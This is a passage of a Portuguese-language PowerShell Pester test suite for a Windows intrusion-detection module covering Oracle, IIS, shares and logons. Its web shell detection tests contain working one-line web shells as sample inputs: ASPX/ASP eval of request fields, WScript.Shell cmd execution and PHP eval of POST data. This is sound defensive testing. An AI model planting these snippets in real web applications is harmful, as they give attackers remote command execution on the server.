        InModuleScope MaisDetect.Protect { $p = Get-MDDefaultPolicy; $p.ClientId = 'x'; $p.Regras.PSObject.Properties.Remove('Winthor'); $a = Join-Path $TestDrive 'velha.json'; $p | ConvertTo-Json -Depth 8 | Set-Content $a; (Import-MDPolicy -Path $a).Regras.Winthor.De | Should -Be -1 }
    }
    It 'senha do Oracle some do comando: <L>' -ForEach @(@{ L = 'exp system/Segredo1@WINT full=y' }, @{ L = 'expdp userid=PCS/Segredo1@WINT' }, @{ L = 'sqlplus sys/"Segredo1"@WINT as sysdba' }, @{ L = 'sqlplus.exe "pcs/Segredo1"' }) {
        InModuleScope MaisDetect.Protect -Parameters @{ L = $L } { $r = Hide-MDSecret $L; $r | Should -Not -Match 'Segredo1'; $r | Should -Match '\*\*\*' }
    }
    It 'horário de atualização <De> a <Ate>, às <H>: <R>' -ForEach @(@{ De = 20; Ate = 23; H = 21; R = $true }, @{ De = 20; Ate = 23; H = 23; R = $false }, @{ De = 22; Ate = 2; H = 1; R = $true }, @{ De = 22; Ate = 2; H = 12; R = $false }, @{ De = -1; Ate = -1; H = 1; R = $false }) {
        InModuleScope MaisDetect.Protect -Parameters @{ De = $De; Ate = $Ate; H = $H; R = $R } { Test-MDUpdateWindow $De $Ate (Get-Date).Date.AddHours($H) | Should -Be $R }
    }
    It 'regra 59: primeira lista cala, troca avisa, cópia grande vira um aviso só, lista vazia não conta' {
        InModuleScope MaisDetect.Protect {
            Mock Get-MDFileSignature { 'Invalida' }; Mock Find-MDWinthorFolder { @('D:\Winthor') }
            $script:est.Winthor = @{ Tarefa = $null; Raizes = 'D:\Winthor'; Pendente = @{}; Desde = $null; Base = $null; BaseDe = '' }
            function L($x) { Step-MDWinthorList -Lista ([string[]]$x) -Policy $script:pol -Estado $script:est }
            $um = @('D:\Winthor\PCSIS132.EXE|10|1', 'D:\Winthor\a.dll|5|1'); L $um; (Avisos59 59).Count | Should -Be 0; (Vistos 59).Count | Should -Be 1
            $script:est.Winthor.Base = $null; L $um; (Vistos 59).Count | Should -Be 1   # relê do disco
            L @(); L $um; (Vistos 59).Count | Should -Be 1
            L @('D:\Winthor\PCSIS132.EXE|11|2', 'D:\Winthor\a.dll|5|1'); $v = Avisos59 59; $v.Count | Should -Be 1; $v[0].Mensagem | Should -Match 'PCSIS132.*Sem assinatura'; $v[0].Acao | Should -Be 'Só observou'
            $n = @($um) + @(1..10 | ForEach-Object { "D:\Winthor\n$_.exe|1|1" }); L $n; (Avisos59 59).Count | Should -Be 1; L $n; $v = Avisos59 59; $v.Count | Should -Be 2; $v[0].Mensagem | Should -Match '11 programas.*10 novos'
            $script:pol.Regras.Winthor = [pscustomobject]@{ Pastas = @(); De = 0; Ate = 24 }; L $um; $n = @($um[0], 'D:\Winthor\a.dll|6|9'); L $n; (Avisos59 59).Count | Should -Be 2; (Vistos 59)[0].Acao | Should -Be 'Só registrou'
        }
    }
    It 'configuração do Winthor: recusa pasta e hora inválidas, grava o resto' {
        InModuleScope MaisDetect.Protect {
            { Set-MDWinthorConfig -Pastas '\\srv\winthor' } | Should -Throw '*Pasta inválida*'; { Set-MDWinthorConfig -Pastas 'C:\Windows' } | Should -Throw '*grande demais*'; { Set-MDWinthorConfig -De 20 } | Should -Throw '*duas horas*'; { Set-MDWinthorConfig -De 99 -Ate 3 } | Should -Throw '*Horário*'
            Mock Install-MDPolicy { Copy-Item -LiteralPath $Path -Destination (Get-MDPolicyPath) -Force }
            $p = Get-MDDefaultPolicy; $p.ClientId = 'x'; $p | ConvertTo-Json -Depth 8 | Set-Content (Get-MDPolicyPath)
            Set-MDWinthorConfig -De 22 -Ate 2; $c = Get-MDWinthorConfig; $c.De | Should -Be 22; $c.Ate | Should -Be 2; @($c.Pastas).Count | Should -Be 0
        }
    }
    It 'listener: lê conexão, máquina, programa e código' {
        InModuleScope MaisDetect.Protect {
            $t = "31-DEC-2026 10:00:01 * (CONNECT_DATA=(SERVICE_NAME=WINT)(CID=(PROGRAM=C:\Winthor\PCSIS132.EXE)(HOST=EST01)(USER=maria))) * (ADDRESS=(PROTOCOL=tcp)(HOST=10.0.0.9)(PORT=50111)) * establish * WINT * 0`r`n" +
                "31-DEC-2026 10:00:02 * service_update * wint * 0`r`n2026-12-31T10:00:03.1-03:00 * (CONNECT_DATA=(CID=(PROGRAM=exp.exe)(HOST=X)(USER=ze))(SERVER=DEDICATED)(SID=W)) * (ADDRESS=(PROTOCOL=tcp)(HOST=10.0.0.10)(PORT=1)) * establish * W * 12505`r`n"
            $l = @(ConvertFrom-MDListenerText $t); $l.Count | Should -Be 2; $l[0].Programa | Should -Be 'PCSIS132.EXE'; $l[0].Ip | Should -Be '10.0.0.9'; $l[0].Usuario | Should -Be 'maria'; $l[1].Codigo | Should -Be 12505
        }
    }
    It 'arquivo lido aos poucos: só linhas inteiras, e recomeça se encolher' {
        InModuleScope MaisDetect.Protect {
            $a = Join-Path $TestDrive 'l.log'; $p = @{}; [IO.File]::WriteAllText($a, "um`ndo"); Read-MDFileTail $a $p | Should -Be "um`n"; [IO.File]::AppendAllText($a, "is`n"); Read-MDFileTail $a $p | Should -Be "dois`n"; Read-MDFileTail $a $p | Should -Be ''
            [IO.File]::WriteAllText($a, "x`n"); Read-MDFileTail $a $p | Should -Be "x`n"
        }
    }
    It 'regra 60, conexões: <Nome>' -ForEach @(
        @{ Nome = 'desconhecida com um programa estranho bloqueia'; N = 120; Ip = '10.0.0.50'; Prog = 'python.exe'; Us = 1; Bloq = 1; Av = 0 }
        @{ Nome = 'servidor de Terminal novo com o Winthor só avisa'; N = 300; Ip = '10.0.0.50'; Prog = 'PCSIS132.EXE'; Us = 20; Bloq = 0; Av = 1 }
        @{ Nome = 'conhecida com 600 não faz nada'; N = 600; Ip = '10.0.0.9'; Prog = 'python.exe'; Us = 1; Bloq = 0; Av = 0 }
        @{ Nome = 'conhecida com volume absurdo só avisa'; N = 1500; Ip = '10.0.0.9'; Prog = 'python.exe'; Us = 1; Bloq = 0; Av = 1 }
        @{ Nome = 'estação nova com pouco uso não faz nada'; N = 20; Ip = '10.0.0.50'; Prog = 'python.exe'; Us = 1; Bloq = 0; Av = 0 }
    ) {
        InModuleScope MaisDetect.Protect -Parameters @{ N = $N; Ip = $Ip; Prog = $Prog; Us = $Us; Bloq = $Bloq; Av = $Av } {
            Idade 'oracle-maquinas' 10 @('10.0.0.9|2000-01-01')
            $c = @(1..$N | ForEach-Object { [pscustomobject]@{ Ip = $Ip; Programa = $Prog; Usuario = "u$($_ % $Us)"; Maquina = 'M'; Codigo = 0 } })
            [void](Invoke-MDListenerLine -Conexoes $c -Policy $script:pol -Estado $script:est); [void](Invoke-MDListenerLine -Conexoes $c[0..2] -Policy $script:pol -Estado $script:est)
            Should -Invoke Block-MDInternalMachine -Times $Bloq -Exactly; (Avisos59 60).Count | Should -Be $Av
        }
    }
    It 'regra 60: enquanto aprende, nada é bloqueado; histórico vira conhecida' {
        InModuleScope MaisDetect.Protect {
            $c = @(1..200 | ForEach-Object { [pscustomobject]@{ Ip = '10.0.0.50'; Programa = 'python'; Usuario = 'u'; Maquina = 'M'; Codigo = 0 } })
            [void](Invoke-MDListenerLine -Conexoes $c -Policy $script:pol -Estado $script:est -Historico); (Read-MDBase 'oracle-maquinas').ContainsKey('10.0.0.50|2000-01-01') | Should -BeTrue
            [void](Invoke-MDListenerLine -Conexoes $c -Policy $script:pol -Estado $script:est); Should -Invoke Block-MDInternalMachine -Times 0 -Exactly
        }
    }
    It 'regra 60, evento 34 no formato <F>: 10 senhas erradas de máquina nova bloqueiam, conhecida avisa' -ForEach @(
        @{ F = 'novo'; T = "LENGTH: '200' ACTION :[7] 'CONNECT' DATABASE USER:[3] 'PCS' PRIVILEGE :[4] 'NONE' CLIENT USER:[2] 'ze' CLIENT TERMINAL:[3] 'PC9' STATUS:[4] '1017' COMMENT`$TEXT: Authenticated by: DATABASE; Client address: (ADDRESS=(PROTOCOL=tcp)(HOST=@IP)(PORT=5000))" }
        @{ F = 'antigo'; T = 'SESSIONID:[4] "1234" USERID:[3] "PCS" USERHOST:[7] "EMP\PC9" ACTION:[3] "100" RETURNCODE:[4] "1017" COMMENT$TEXT:[90] "Authenticated by: DATABASE; Client address: (ADDRESS=(PROTOCOL=tcp)(HOST=@IP)(PORT=5000))"' }
    ) {
        InModuleScope MaisDetect.Protect -Parameters @{ T = $T } {
            Idade 'oracle-maquinas' 10 @('10.0.0.9|2000-01-01')
            foreach ($ip in '10.0.0.50', '10.0.0.9') {
                $x = "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System/><EventData><Data>$([Security.SecurityElement]::Escape($T.Replace('@IP', $ip)))</Data></EventData></Event>"
                $e = ConvertFrom-MDOracleEvent $x; $e.Codigo | Should -Be 1017; $e.Conta | Should -Be 'PCS'; $e.Ip | Should -Be $ip; $e.Maquina | Should -Be 'PC9'
                1..9 | ForEach-Object { Invoke-MDOracleEvent -XmlTexto $x -Policy $script:pol -Estado $script:est | Should -Be '' }; [void](Invoke-MDOracleEvent -XmlTexto $x -Policy $script:pol -Estado $script:est)
            }
            Should -Invoke Block-MDInternalMachine -Times 1 -Exactly -ParameterFilter { $Ip -eq '10.0.0.50' }; Should -Invoke Block-MDInternalMachine -Times 1 -Exactly; (Avisos59 60).Count | Should -Be 1
        }
    }
    It 'regra 60: SYS de máquina nova avisa uma vez e não bloqueia; local e sem privilégio não' {
        InModuleScope MaisDetect.Protect {
            Idade 'oracle-adm' 10
            function E($conta, $priv, $ip) { Invoke-MDOracleEvent -XmlTexto "<Event><EventData><Data>ACTION :[7] 'CONNECT' DATABASE USER:[$($conta.Length)] '$conta' PRIVILEGE :[6] '$priv' STATUS:[1] '0' Client address: (ADDRESS=(PROTOCOL=tcp)(HOST=$ip)(PORT=1))</Data></EventData></Event>" -Policy $script:pol -Estado $script:est }
            E 'SYS' 'SYSDBA' '10.0.0.70' | Should -Be 'Avisou'; E 'SYS' 'SYSDBA' '10.0.0.70' | Should -Be ''; E 'SYS' 'SYSDBA' '10.0.0.1' | Should -Be ''; E 'PCS' 'NONE' '10.0.0.71' | Should -Be ''; Should -Invoke Block-MDInternalMachine -Times 0 -Exactly
        }
    }
    It 'regra 60 nas máquinas Windows: SYS pela linha de comando e muitas conexões de um programa' {
        InModuleScope MaisDetect.Protect {
            Idade 'oracle-adm' 10; Idade 'oracle-programas' 10
            $p = Proc 'C:\ora\bin\sqlplus.exe' 'C:\Windows\System32\cmd.exe' 'sqlplus system/Abc123@WINT'; Invoke-MDProcessRule -Processo $p -Policy $script:pol -Estado $script:est | Should -Be 'Avisou'; Invoke-MDProcessRule -Processo $p -Policy $script:pol -Estado $script:est | Should -Be ''
            (Avisos59 60)[0].Mensagem | Should -Not -Match 'Abc123'
            Invoke-MDProcessRule -Processo (Proc 'C:\ora\bin\sqlplus.exe' '' 'sqlplus pcs/x@WINT' 'EMP\ana') -Policy $script:pol -Estado $script:est | Should -Be ''
            Invoke-MDNetworkFinding -Achado @('oracle', '9', 'C:\x\tenta.exe', '10.0.0.5', '60') -Policy $script:pol -Estado $script:est | Should -Be 'Avisou'
            Invoke-MDNetworkFinding -Achado @('oracle', '9', 'P:\Winthor\PCSIS132.exe', '10.0.0.5', '60') -Policy $script:pol -Estado $script:est | Should -Be ''
        }
    }
    It 'regra 61: aprende o horário do backup' {
        InModuleScope MaisDetect.Protect {
            Idade 'copia-banco' 10; $d = (Get-Date).Date.AddHours(2)
            Test-MDHourHabit 'copia-banco' 'exp~bkp' $d.AddDays(-2) | Should -Be 'fora'; Test-MDHourHabit 'copia-banco' 'exp~bkp' $d.AddDays(-1).AddHours(1) | Should -Be 'fora'; Test-MDHourHabit 'copia-banco' 'exp~bkp' $d | Should -Be 'normal'
            Test-MDHourHabit 'copia-banco' 'exp~bkp' $d.AddHours(12) | Should -Be 'fora'; Test-MDHourHabit 'copia-banco' 'exp~outro' $d | Should -Be 'fora'
            $p = Proc 'C:\ora\bin\exp.exe' '' 'exp pcs/Abc123@WINT full=y'; Invoke-MDProcessRule -Processo $p -Policy $script:pol -Estado $script:est | Should -Be 'Só observou'; (Avisos59 61)[0].Mensagem | Should -Not -Match 'Abc123'
            Invoke-MDProcessRule -Processo (Proc 'C:\ora\bin\exp.exe' '' 'exp help=y') -Policy $script:pol -Estado $script:est | Should -Be ''
        }
    }
    It 'regras 62 e 65, processo filho: <Pai> abre <F>: regra <R>' -ForEach @(
        @{ Pai = 'oracle.exe'; F = 'cmd.exe'; L = 'cmd /c whoami'; R = 62; G = 'Critico' }, @{ Pai = 'extjob.exe'; F = 'cmd.exe'; L = 'cmd /c D:\rotina\bkp.bat'; R = 62; G = 'Alerta' }
        @{ Pai = 'spoolsv.exe'; F = 'powershell.exe'; L = 'powershell'; R = 65; G = 'Critico' }, @{ Pai = 'spoolsv.exe'; F = 'splwow64.exe'; L = ''; R = 0; G = '' }, @{ Pai = 'spoolsv.exe'; F = 'rundll32.exe'; L = 'rundll32 x.dll'; R = 0; G = '' }
    ) {
        InModuleScope MaisDetect.Protect -Parameters @{ Pai = $Pai; F = $F; L = $L; R = $R; G = $G } {
            $f = Invoke-MDProcessRule -Processo (Proc "C:\Windows\System32\$F" "C:\x\$Pai" $L) -Policy $script:pol -Estado $script:est
            if ($R -eq 0) { $f | Should -Be '' } else { $f | Should -Be @{ 62 = 'Só observou'; 65 = 'Avisou' }[$R]; (Avisos59 $R)[0].Gravidade | Should -Be $G }; Should -Invoke Suspend-MDProcess -Times 0 -Exactly
        }
    }
    It 'regra 64: base calada, novo e aberto avisam, impressora e fechar não' {
        InModuleScope MaisDetect.Protect {
            function S($n, $a) { [pscustomobject]@{ Nome = $n; Caminho = "D:\$n"; Tipo = 0; Aberto = $a } }; function M($l) { Invoke-MDShareMinute -Policy $script:pol -Estado $script:est -Lista $l; (Avisos59 64).Count }
            M @((S 'A' $true), (S 'B' $false)) | Should -Be 0; (Vistos 64).Count | Should -Be 1; M @((S 'A' $true), (S 'B' $false), (S 'print$' $false)) | Should -Be 0
            $script:est.ShareCmd = @{ Quando = (Get-Date); Usuario = 'EMP\ze'; Linha = 'net share C=D:\C' }
            M @((S 'A' $false), (S 'B' $false), (S 'C' $false)) | Should -Be 1; (Avisos59 64)[0].Usuario | Should -Be 'EMP\ze'; M @((S 'A' $false), (S 'B' $true), (S 'C' $false)) | Should -Be 2; (Avisos59 64)[0].Mensagem | Should -Match 'passou a aceitar'
        }
    }
    It 'regra 64: permissão <Sddl>: <R>' -ForEach @(@{ Sddl = 'D:(A;;FA;;;WD)'; R = $true }, @{ Sddl = 'D:(A;;0x1200a9;;;WD)'; R = $false }, @{ Sddl = 'D:(A;;FA;;;BA)(A;;0x1301bf;;;AU)'; R = $false }, @{ Sddl = 'D:(A;;0x1301bf;;;WD)'; R = $true }) {
        InModuleScope MaisDetect.Protect -Parameters @{ Sddl = $Sddl; R = $R } { if ($IsLinux) { Set-ItResult -Skipped -Because 'só no Windows'; return }; $s = New-Object Security.AccessControl.RawSecurityDescriptor($Sddl); $b = New-Object byte[] $s.BinaryLength; $s.GetBinaryForm($b, 0); Test-MDShareOpen $b | Should -Be $R }
    }
    It 'regra 63: <Tipo> avisa, e o que se repete no horário para' -ForEach @(@{ Tipo = 'leu'; A = @('leu', 'ana', '60', 'Dados', 'D:\Dados\a.xls') }, @{ Tipo = 'apagou'; A = @('apagou', 'ana', '100', 'Dados', 'D:\Dados\a.xls', '1') }) {
        InModuleScope MaisDetect.Protect -Parameters @{ A = $A } {
            Mock Get-MDShareClient { @{ Ip = '10.0.0.8'; Texto = '' } }; Idade 'arquivos-massa' 10
            Invoke-MDShareFinding -Achado $A -Policy $script:pol -Estado $script:est | Should -Be 'Só observou'; $v = (Avisos59 63)[0]; $v.Origem | Should -Be '10.0.0.8'; $v.Usuario | Should -Be 'ana'
            $h = (Get-Date).Hour; $it = "leu~ana~dados"; if ($A[0] -eq 'apagou') { $it = 'apagou~dados' }; Idade 'arquivos-massa' 10 @("$it|$((Get-Date).AddDays(-1).ToString('yyyy-MM-dd'))|$h", "$it|$((Get-Date).AddDays(-2).ToString('yyyy-MM-dd'))|$h"); $script:est.Avisos.Clear()
            Invoke-MDShareFinding -Achado $A -Policy $script:pol -Estado $script:est | Should -Be ''
        }
    }
    It 'regra 66: <Nome>' -ForEach @(
        @{ Nome = 'clicado no zip, sem assinatura: pausa'; C = 'C:\Users\ze\AppData\Local\Temp\2\Rar$EX1\boleto.exe'; P = 'C:\Program Files\WinRAR\WinRAR.exe'; A = 'Invalida'; R = 'Pausou o programa' }
        @{ Nome = 'do computador de quem acessa: pausa'; C = '\\tsclient\C\x\y.exe'; P = 'C:\Windows\explorer.exe'; A = 'Invalida'; R = 'Pausou o programa' }
        @{ Nome = 'assinado: só registra'; C = 'C:\Users\ze\AppData\Local\Temp\a.exe'; P = 'C:\Windows\explorer.exe'; A = 'Valida'; R = 'reg' }
        @{ Nome = 'aberto por outro programa: só avisa'; C = 'C:\Users\ze\AppData\Local\Temp\a.exe'; P = 'D:\Sistema\app.exe'; A = 'Invalida'; R = 'Avisou' }
        @{ Nome = 'instalador: só registra'; C = 'C:\Users\ze\AppData\Local\Temp\is-AB12.tmp\setup.tmp'; P = 'C:\Users\ze\Downloads\setup.exe'; A = 'Invalida'; R = 'reg' }
        @{ Nome = 'rotina do Winthor: só avisa'; C = 'C:\Users\ze\AppData\Local\Temp\winthor\atualiza.exe'; P = 'C:\Windows\explorer.exe'; A = 'Invalida'; R = 'Avisou' }
        @{ Nome = 'assinatura não conferida: só avisa'; C = 'C:\Users\ze\AppData\Local\Temp\a.exe'; P = 'C:\Windows\explorer.exe'; A = 'Duvidosa'; R = 'Avisou' }
        @{ Nome = 'Downloads fica de fora'; C = 'C:\Users\ze\Downloads\a.exe'; P = 'C:\Windows\explorer.exe'; A = 'Invalida'; R = '' }
        @{ Nome = 'programa instalado fica de fora'; C = 'C:\Program Files\X\a.exe'; P = 'C:\Windows\explorer.exe'; A = 'Invalida'; R = '' }
    ) {
        InModuleScope MaisDetect.Protect -Parameters @{ C = $C; P = $P; A = $A; R = $R } {
            $script:ass = $A; Mock Get-MDQuickSignature { $script:ass }; $q = Proc $C $P $C
            $f = Invoke-MDProcessRule -Processo $q -Policy $script:pol -Estado $script:est; if ($R -eq 'reg') { (Vistos 66)[0].Acao | Should -Be 'Só registrou' } else { $f | Should -Be $R }
            Should -Invoke Suspend-MDProcess -Times ([int]($R -eq 'Pausou o programa')) -Exactly
        }
    }
    It 'regra 67: aprende 14 dias; depois avisa máquina nova uma vez' {
        InModuleScope MaisDetect.Protect {
            function L($ip, $nome, $mac, $u = 'ana') { Invoke-MDEnvironmentLogon -Logon @($ip, $u, '3', '', 'EMP', $nome, '', '') -Policy $script:pol -Estado $script:est -Mac $mac }
            L '10.0.0.20' 'PC20' 'AABBCC000020' | Should -Be ''; $script:est.Maquinas.Mudou | Should -BeTrue
            Idade 'maquinas' 20 @('mac:AABBCC000020', 'nome:pc30'); $script:est.Maquinas = $null
            L '10.0.0.99' '' 'AABBCC000020' | Should -Be ''; L '10.0.0.31' 'PC30' 'AABBCC000099' | Should -Be ''; L '10.0.0.32' '' 'AABBCC000099' | Should -Be ''
            L '10.0.0.40' 'NOTE' 'AABBCC000040' | Should -Be 'Só observou'; L '10.0.0.40' 'NOTE' 'AABBCC000040' | Should -Be ''; (Avisos59 67)[0].Mensagem | Should -Match '10.0.0.40 \(NOTE\).*AA-BB-CC-00-00-40'
            L '10.7.0.5' '' '' | Should -Be 'Só observou'; L '10.7.0.6' '' '' | Should -Be ''; L '10.0.0.41' '' '' 'PC30$' | Should -Be ''; L '10.0.0.1' 'X' 'AABBCC000041' | Should -Be ''; L '203.0.113.5' 'Y' '' | Should -Be ''
        }
    }
    It 'regra 68: <U> pelo tipo <T>: <R>' -ForEach @(@{ U = 'coletor01'; T = '10'; R = 'Só observou' }, @{ U = 'svcbkp'; T = '10'; R = 'Só observou' }, @{ U = 'coletor01'; T = '3'; R = '' }, @{ U = 'ana'; T = '10'; R = '' }) {
        InModuleScope MaisDetect.Protect -Parameters @{ U = $U; T = $T; R = $R } { $script:MDContasServico = @{ svcbkp = $true }; Idade 'rdp-servico' 20; $l = @('10.0.0.20', $U, $T, '', 'EMP', '', '1', ''); Invoke-MDLogonRule -Logon $l -Policy $script:pol -Estado $script:est | Should -Be $R; Invoke-MDLogonRule -Logon $l -Policy $script:pol -Estado $script:est | Should -Be '' }
    }
    It 'regra 69: NTLMv1 avisa uma vez por máquina, anônimo não; SMBv1 pela sessão' {
        InModuleScope MaisDetect.Protect {
            function L($ip, $u) { Invoke-MDEnvironmentLogon -Logon @($ip, $u, '3', '', 'EMP', 'COL1', '1', '1') -Policy $script:pol -Estado $script:est -Mac '' }
            L '10.0.0.20' 'ANONYMOUS LOGON' | Should -Be ''; L '10.0.0.20' 'ana' | Should -Be 'Só observou'; L '10.0.0.20' 'ze' | Should -Be ''
            Mock Get-MDSmb1Enabled { $true }; Mock Get-CimInstance { [pscustomobject]@{ Dialect = '1.5'; ClientComputerName = '10.0.0.30'; ClientUserName = 'EMP\col' }; [pscustomobject]@{ Dialect = '3.1.1'; ClientComputerName = '10.0.0.31'; ClientUserName = 'x' } }
            Invoke-MDSmb1Check -Policy $script:pol -Estado $script:est; (Avisos59 69).Count | Should -Be 2; (Avisos59 69)[0].Mensagem | Should -Match '10.0.0.30.*SMBv1'
        }
    }
    It 'conferência do minuto e notas não dão erro sem Oracle nem Winthor' {
        InModuleScope MaisDetect.Protect { Mock Write-MDLog {}; Invoke-MDEnvironmentMinute -Policy $script:pol -Estado $script:est; Should -Invoke Write-MDLog -Times 0 -Exactly; $n = Get-MDEnvironmentNote $script:pol; $n[59] | Should -Match 'Não achei'; $n[62] | Should -Match 'não está nesta'; $n[67] | Should -Match '14 dias' }
    }
}

Describe 'Invasão pelo IIS (70, 71 e minerador no Temp do pool)' {
    BeforeAll {
        InModuleScope MaisDetect.Protect {
            function script:Proc([string]$Cam, [string]$Linha, [string]$Usuario = 'IIS APPPOOL\DefaultAppPool', [string]$Pai = 'C:\Windows\System32\cmd.exe', [string]$Logon = '0x5a1') {
                [pscustomobject]@{ Nome = $Cam.Split('\')[-1]; Caminho = $Cam; Linha = $Linha; Usuario = $Usuario; Pai = $Pai; PaiPid = 10; Pid = 4242; LogonId = $Logon; UsuarioAlvo = '' }
            }
        }
    }
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid())
        InModuleScope MaisDetect.Protect {
            Mock Get-MDQuickSignature { if ($Caminho -match 'Program Files|assinado') { 'Valida' } else { 'Invalida' } }
            Mock Test-MDOwnFile { $false }
        }
    }
    It 'pega o programa e os scripts do caso real' {
        InModuleScope MaisDetect.Protect {
            $t = 'C:\Users\DefaultAppPool\AppData\Local\Temp'
            $h = Test-MDProcessRule -Processo (Proc "$t\wa2b4e.exe" "$t\wa2b4e.exe -c c2.json"); $h.Regra | Should -Be 70; $h.Pausar | Should -BeTrue
            $h = Test-MDProcessRule -Processo (Proc 'C:\Windows\System32\cmd.exe' "cmd /c `"$t\rwa2b4e.cmd`""); $h.Regra | Should -Be 70; $h.Pausar | Should -BeTrue
            $h = Test-MDProcessRule -Processo (Proc 'C:\Windows\System32\cmd.exe' "cmd.exe /c $t\wa2b4e.cmd" 'WORKGROUP\SRV$' 'C:\Windows\System32\inetsrv\w3wp.exe' '0x3e4'); $h.Regra | Should -Be 70
            (Test-MDProcessRule -Processo (Proc 'C:\Windows\Temp\x.exe' 'x.exe' 'WORKGROUP\SRV$' 'C:\Windows\System32\cmd.exe' '0x3e4')).Regra | Should -Be 70
        }
    }
    It 'não acusa o que um site legítimo faz' {
        InModuleScope MaisDetect.Protect {
            Test-MDProcessRule -Processo (Proc 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe' 'csc.exe /noconfig /fullpaths @"C:\Windows\Temp\abc.cmdline"' 'IIS APPPOOL\Loja' 'C:\Windows\System32\inetsrv\w3wp.exe') | Should -BeNullOrEmpty
            Test-MDProcessRule -Processo (Proc 'C:\inetpub\wwwroot\loja\bin\wkhtmltopdf.exe' 'wkhtmltopdf.exe C:\Windows\Temp\a.html C:\Windows\Temp\a.pdf' 'IIS APPPOOL\Loja' 'C:\Windows\System32\inetsrv\w3wp.exe') | Should -BeNullOrEmpty
            Test-MDProcessRule -Processo (Proc 'C:\Users\DefaultAppPool\AppData\Local\Temp\assinado.exe' 'assinado.exe') | Should -BeNullOrEmpty
            # instalador e usuário comum na própria pasta temporária não são o servidor do site
            Test-MDProcessRule -Processo (Proc 'C:\Users\maria\AppData\Local\Temp\setup.exe' 'setup.exe' 'CLIENTE\maria' 'C:\Windows\explorer.exe') | Should -BeNullOrEmpty
            Test-MDProcessRule -Processo (Proc 'C:\Windows\System32\cmd.exe' 'cmd /c C:\Users\maria\AppData\Local\Temp\a.bat' 'CLIENTE\maria' 'C:\Windows\explorer.exe') | Should -BeNullOrEmpty
        }
    }
    It 'reconhece web shell' {
        InModuleScope MaisDetect.Protect {
            $q = [char]34
            foreach ($c in @(
                @('.aspx', "<%@ Page Language=${q}Jscript${q}%><%eval(Request.Item[${q}pass${q}],${q}unsafe${q});%>"),
                @('.asp', "<%eval request(${q}cmd${q})%>"),
                @('.asp', "<%Set s=Server.CreateObject(${q}WScript.Shell${q}) : Set r=s.Exec(${q}cmd.exe /c ${q} & Request.Form(${q}c${q}))%>"),
                @('.aspx', "<% var p = new ProcessStartInfo(); p.FileName = ${q}cmd.exe${q}; p.Arguments = ${q}/c ${q} + Request[${q}c${q}]; Process.Start(p); %>"),
                @('.ashx', "byte[] k = c.Request.BinaryRead(c.Request.ContentLength); Assembly.Load(Decrypt(k)).CreateInstance(${q}U${q});"),
                @('.php', "<?php @eval(`$_POST['a']); ?>"))) {
                Test-MDWebShellText -Texto $c[1] -Extensao $c[0] | Should -Not -BeNullOrEmpty -Because $c[1]
            }
        }
    }
    It 'não acusa página comum' {
        InModuleScope MaisDetect.Protect {
            $q = [char]34
            foreach ($c in @(
                @('.aspx', "<%# Eval(${q}Nome${q}) %> <% var id = Request.QueryString[${q}id${q}]; %>"),
                @('.aspx', "<%# DataBinder.Eval(Container.DataItem, ${q}x${q}) %>"),
                @('.cshtml', "@{ var id = Request[${q}id${q}]; var a = Assembly.Load(${q}Relatorios${q}); }"),
                @('.aspx', "var p = Process.Start(Server.MapPath(${q}~/bin/gera.exe${q})); var n = Request.Form[${q}nome${q}];"),
                @('.asp', "<% Execute(${q}x=1${q}) : nome = Request(${q}nome${q}) %>"),
                @('.php', "<?php `$x = `$_POST['a']; `$db->exec('delete from t'); mysqli_real_escape_string(`$x); ?>"))) {
                Test-MDWebShellText -Texto $c[1] -Extensao $c[0] | Should -BeNullOrEmpty -Because $c[1]
            }
        }
    }
    It 'web shell certeiro vai para a quarentena, uma vez, e volta com Desfazer' {
        $raiz = Join-Path $TestDrive ('site' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path (Join-Path $raiz 'upload') -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $raiz 'ok.aspx') -Value '<%# Eval("Nome") %>'
        Set-Content -LiteralPath (Join-Path $raiz 'upload/x.aspx') -Value '<%@ Page Language="Jscript"%><%eval(Request.Item["p"],"unsafe");%>'
        InModuleScope MaisDetect.Protect -Parameters @{ raiz = $raiz } {
            $pol = Import-MDPolicy; $est = New-MDRuleState
            Invoke-MDWebShellMinute -Policy $pol -Estado $est -Raiz $raiz
            $est['WebShell'].Prox = [datetime]::MinValue
            Invoke-MDWebShellMinute -Policy $pol -Estado $est -Raiz $raiz
            $a = @(Get-MDProtectAlert | Where-Object { $_.Regra -eq 71 })
            $a.Count | Should -Be 1; $a[0].Mensagem | Should -Match 'x\.aspx'
            Test-Path -LiteralPath (Join-Path $raiz 'upload/x.aspx') | Should -BeFalse
            Test-Path -LiteralPath (Join-Path $raiz 'ok.aspx') | Should -BeTrue
            $q = @(Get-MDAction -Status Ativa | Where-Object Tipo -eq 'Quarentena'); $q.Count | Should -Be 1
            Undo-MDAction -Id $q[0].Id -Confirm:$false | Out-Null
            Test-Path -LiteralPath (Join-Path $raiz 'upload/x.aspx') | Should -BeTrue
        }
    }
}

Describe 'Vigia de mineração: programa deixado pelo site' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid()); [void][IO.Directory]::CreateDirectory($env:MAISDETECT_HOME)
        InModuleScope MaisDetect.Protect {
            Mock Get-MDQuickSignature { 'Invalida' }; Mock Get-MDFileSignature { 'Invalida' }; Mock Get-MDPersistItem { }
            Mock Get-MDOutboundConnection { }; Mock Get-MDPoolAddress { @{} }; Mock Test-MDWebAccount { $false }; Mock Get-MDFileMark { $null }
        }
    }
    It 'com CPU alta vira prova forte; sem CPU só alerta; usuário comum não entra' {
        InModuleScope MaisDetect.Protect {
            $t = 'C:\Users\DefaultAppPool\AppData\Local\Temp'
            $script:P = @(
                [pscustomobject]@{ ProcessId = 700; Name = 'wa2b4e.exe'; ExecutablePath = "$t\wa2b4e.exe"; CommandLine = 'wa2b4e.exe'; KernelModeTime = [long]0; UserModeTime = 0 }
                [pscustomobject]@{ ProcessId = 701; Name = 'cmd.exe'; ExecutablePath = 'C:\Windows\System32\cmd.exe'; CommandLine = "cmd /c $t\rwa2b4e.cmd"; KernelModeTime = [long]0; UserModeTime = 0 }
                [pscustomobject]@{ ProcessId = 702; Name = 'app.exe'; ExecutablePath = 'C:\Users\maria\AppData\Local\Temp\app.exe'; CommandLine = 'app.exe'; KernelModeTime = [long]0; UserModeTime = 0 })
            Mock Get-MDProcessTable { $script:P }
